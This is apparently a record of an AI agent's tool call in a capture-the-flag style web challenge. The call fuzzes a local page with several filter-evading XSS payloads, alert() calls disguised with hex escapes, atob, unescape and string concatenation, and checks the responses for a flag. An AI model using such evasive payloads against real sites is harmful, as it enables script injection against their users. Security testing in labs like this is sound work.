# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"max-requests":5,"query":{"name":"{{list::row(alert('XS\\x53')|alert(/XSS/.source)|alert(unescape('%58SS'))|alert(atob('WFNT'))|alert(\"XS\"+\"S\"))}}","save-packet":false},"regexp-match":"success|Oops|Failed|flag","url":"http://127.0.0.1:32847/page"},"identifier":"batch_plain_eval_forms"}
```

